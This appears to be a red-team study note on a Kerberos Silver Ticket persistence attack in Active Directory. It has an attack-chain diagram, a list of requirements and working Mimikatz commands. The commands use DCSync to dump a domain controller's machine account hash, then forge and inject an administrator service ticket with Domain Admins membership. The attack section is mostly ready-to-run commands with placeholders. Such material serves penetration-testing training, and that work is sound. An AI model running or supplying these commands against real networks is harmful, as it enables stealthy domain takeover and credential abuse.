### Silver Ticket Attack: Persistence
```mermaid
flowchart LR
    %% Node Styling
    classDef default fill:#1f2937,stroke:#4b5563,stroke-width:2px,color:#fff;
    classDef critical fill:#7f1d1d,stroke:#ef4444,stroke-width:2px,color:#fff;

    A[Reconnaissance] --> B[Enumeration]
    B --> C[Local Privilege Escalation]
    C --> D[Admin Reconnaissance]
    D --> E[Lateral Movement]
    E --> F[Domain Admin]
    F --> G[Cross-Domain]
    G --> H[Persistence]

    %% Apply highlight to critical milestone
    class H critical;
```
#### Silver Ticket Reqs
- Domain SID
- Service account/ machine hash
- Domain Name
- SIDS (cross forest)

> Once we get the control of the DC we can extract the service account hash and use it to forge a silver ticket. A silver ticket represents the TGS. This attack is stealthier than GoldenTicket attack as there is no interaction between the employee and the DC. We forge our own silver TGS/SilverTicket

```sh
# Extract machine account hash
Invoke-Mimikatz -Command '"lsadump::dcsync /user:cyberwarfare \dc-01$"'
whoami /all #get the domain sid
# Forge ticket
Invoke-Mimikatz -Command '"
kerberos::golden
/user:administrator
/domain:cyberwarfare.corp
/sid:<domain-sid>
/target:DC-01.cyberwarfare.corp
/service:cifs
/rc4:<ntlm-machinehash>
/id:500
/groups:512
/startoffset:0
/endin:600
/renewmax:10080
/ptt"' -Verbose
```